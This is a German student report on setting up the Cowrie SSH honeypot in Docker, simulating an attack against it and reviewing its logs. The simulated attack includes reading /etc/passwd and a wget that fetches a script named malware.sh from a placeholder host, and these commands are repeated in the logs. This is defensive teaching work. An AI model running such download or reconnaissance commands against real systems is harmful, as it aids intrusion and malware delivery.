# Auftrag Honeypots – Cowrie

**Modul:** M182 · **Name:** Dominik Hausammann · **Datum:** 02.12.2026
**Gewählter Honeypot:** Cowrie (SSH/Telnet-Honeypot) · **Variante:** Docker-Container auf Windows (Docker Desktop)

---

## 1. Was ist Cowrie?

Cowrie ist ein **Medium-Interaction-Honeypot** für **SSH und Telnet**. Er spielt einem Angreifer einen echten Linux-Server vor (Fake-Dateisystem, Fake-Befehle), führt aber nichts wirklich aus.

Cowrie protokolliert:
- Login-Versuche mit Benutzername und Passwort
- IP-Adresse und SSH-Client des Angreifers
- alle eingegebenen Befehle
- Dateien, die der Angreifer herunterlädt (mit SHA-256-Hash)
- die ganze Sitzung als TTY-Aufnahme

**Einsatz:** SSH-Brute-Force erkennen, Passwortlisten und Malware von Angreifern sammeln, Angreifer im internen Netz früh entdecken.

---

## 2. Installation

Voraussetzung: Docker Desktop ist installiert.

### 2.1 Docker prüfen und Image holen
```powershell
docker --version
docker pull cowrie/cowrie:latest
docker images
```
<img width="983" height="276" alt="image" src="https://github.com/user-attachments/assets/e9519ffa-07d6-47c4-b1dd-d2881a9ea830" />


### 2.2 Container starten
```powershell
docker run -d --name cowrie -p 2222:2222 cowrie/cowrie:latest
docker ps
```
Cowrie läuft jetzt und hört auf **Port 2222** (SSH).

<img width="1892" height="310" alt="image" src="https://github.com/user-attachments/assets/90066185-d79a-4f93-ba97-492fc2e41927" />


Mit Docker ist die Installation sehr einfach: Man braucht keinen eigenen Benutzer, kein Python und keine Konfiguration. Ohne Docker müsste man Cowrie mit Python in einer venv installieren und unter einem eigenen Benutzer starten, weil Cowrie nicht als root laufen darf.

---

## 3. Test / Angriff

### 3.1 Login per SSH
```powershell
ssh root@127.0.0.1 -p 2222
```
- Passwort `123456` → **abgelehnt** (`Permission denied`)
- Passwort `test123` → **Login erfolgreich**

Danach erscheint ein echt wirkender Debian-Login-Banner, der Prompt heisst `root@svr04:~#`.

<img width="927" height="238" alt="image" src="https://github.com/user-attachments/assets/d5af8461-b2bf-40ee-a75d-82c8fe22e4ed" />


### 3.2 Befehle als Angreifer
```bash
whoami
uname -a
cat /etc/passwd
wget http://example.com/malware.sh
```
- `whoami` → `root`
- `uname -a` → `Linux svr04 6.1.0-21-amd64 ... Debian` (gefälscht)
- `cat /etc/passwd` → gefälschte Datei mit Fake-Benutzer `phil`
- `wget` → Download wird scheinbar ausgeführt und als `/root/malware.sh` gespeichert

<img width="967" height="719" alt="image" src="https://github.com/user-attachments/assets/54bc5e91-3ab5-4763-92fd-ce41298fab25" />


### 3.3 Weiterspringen auf eine andere Maschine
```bash
ssh root@host.docker.internal -p 2222
```
Cowrie spielt auch diese Verbindung nur vor. Es erscheint eine zweite Fake-Maschine (`root@host:~#`), obwohl keine echte Verbindung aufgebaut wird. Befehle wie `docker` gibt es im Honeypot nicht (`command not found`).

<img width="975" height="175" alt="image" src="https://github.com/user-attachments/assets/813946cf-551a-4b6e-87ca-53db6c47c967" />

---

## 4. Was wurde protokolliert?

```powershell
docker logs cowrie
```

### Verbindung und Angreifer
```
New connection: 172.17.0.1:57484 (172.17.0.2:2222) [session: 05b1f8d8e715]
Remote SSH version: SSH-2.0-OpenSSH_for_Windows_9.5
SSH client hassh fingerprint: 701158e75b508e76f0410d5d22ef9df0
```
Cowrie erkennt die IP, den SSH-Client (sogar dass er von Windows kommt) und einen Fingerabdruck des Clients (hassh).

### Login-Versuche
```
login attempt [root/123456] failed
login attempt [root/test123] succeeded
```
Die Passwörter werden im Klartext gespeichert.

<img width="1247" height="123" alt="image" src="https://github.com/user-attachments/assets/155dfeb1-d7a8-431c-aba6-d4899709464c" />


### Befehle und Download
```
CMD: whoami
CMD: uname -a
CMD: cat /etc/passwd
CMD: wget http://example.com/malware.sh
Downloaded URL (http://example.com/malware.sh) with SHA-256 25ddf2c883e0d1958ea971d279a7e4f0fd446724ee3db7db19dadabd4a62e484 to var/lib/cowrie/downloads/25ddf2c8...
CMD: ssh root@host.docker.internal -p 2222
Closing TTY Log: var/lib/cowrie/tty/60d0f561... after 185393 milliseconds
```

<img width="1903" height="427" alt="image" src="https://github.com/user-attachments/assets/da6b2553-4536-4651-a91e-04417647cb6e" />

### 4.1 Heruntergeladene Datei sichern und prüfen
Das Cowrie-Image enthält keine Shell und kein `ls` (sogenanntes "distroless"-Image), deshalb kopiert man die Datei mit `docker cp` aus dem Container:
```powershell
docker inspect -f '{{.Config.WorkingDir}}' cowrie      # /cowrie/cowrie-git
docker cp cowrie:/cowrie/cowrie-git/var/lib/cowrie/downloads ./downloads
dir downloads
Get-FileHash .\downloads\25ddf2c883e0d1958ea971d279a7e4f0fd446724ee3db7db19dadabd4a62e484
```
Ergebnis: Die Datei ist 577 Bytes gross, der SHA-256-Hash `25DDF2C8...E484` ist **identisch** mit dem Hash im Log. Cowrie hat die Datei also unverändert gesichert.

<img width="1264" height="264" alt="image" src="https://github.com/user-attachments/assets/984ac266-d0a7-4c49-90b7-d027fb775ed8" />

<img width="1885" height="155" alt="image" src="https://github.com/user-attachments/assets/63dc1cb0-28cd-40f3-88da-4ab20260eafc" />


### 4.2 Aufräumen
```powershell
docker stop cowrie
docker rm cowrie
```

---

## 5. Erkenntnisse

- **Alles wird geloggt:** IP, SSH-Client, Benutzername, Passwort und jeder Befehl. Man sieht genau, welche Passwörter Angreifer ausprobieren und was sie nach dem Login machen.
- **Sehr glaubwürdig:** Banner, Hostname, Kernel-Version und `/etc/passwd` wirken echt. Sogar ein `ssh` auf eine weitere Maschine wird vorgespielt. Ein Angreifer merkt nicht sofort, dass er in einem Honeypot ist.
- **Malware wird gesammelt:** Downloads mit `wget` werden wirklich heruntergeladen und mit SHA-256-Hash gespeichert. Den Hash kann man z. B. bei VirusTotal prüfen.
- **Sicher für den Host:** Befehle laufen nur in der Simulation. Der Container ist zusätzlich minimal gebaut (kein `ls`, keine Shell), das heisst weniger Angriffsfläche.
- **Grenzen:** Erfahrene Angreifer können Cowrie erkennen, z. B. am Standard-Hostname `svr04`, am immer gleichen Fake-Dateisystem oder am Fake-Benutzer `phil`. Für den echten Einsatz sollte man das anpassen.
- **Installation mit Docker** war sehr einfach (ein Befehl). Heruntergeladene Malware darf man nie in ein Git-Repo committen.

### Wo ist Cowrie im Alltag sinnvoll?
- **In der DMZ oder Cloud** (z. B. auf Port 22 einer AWS-Instanz), um echte SSH-Angriffe aus dem Internet zu sammeln
- **Im internen Netz** als Fake-Server: Jeder Login ist verdächtig und ein Hinweis auf einen Angreifer im Netz
- **Für Threat Intelligence:** Passwortlisten und Malware von Angreifern sammeln und die Logs (JSON) an ein SIEM weiterleiten

---

## 6. Quellen
- Cowrie GitHub: https://github.com/cowrie/cowrie
- Cowrie Dokumentation: https://docs.cowrie.org
- Liste Honeypots: https://github.com/paralax/awesome-honeypots
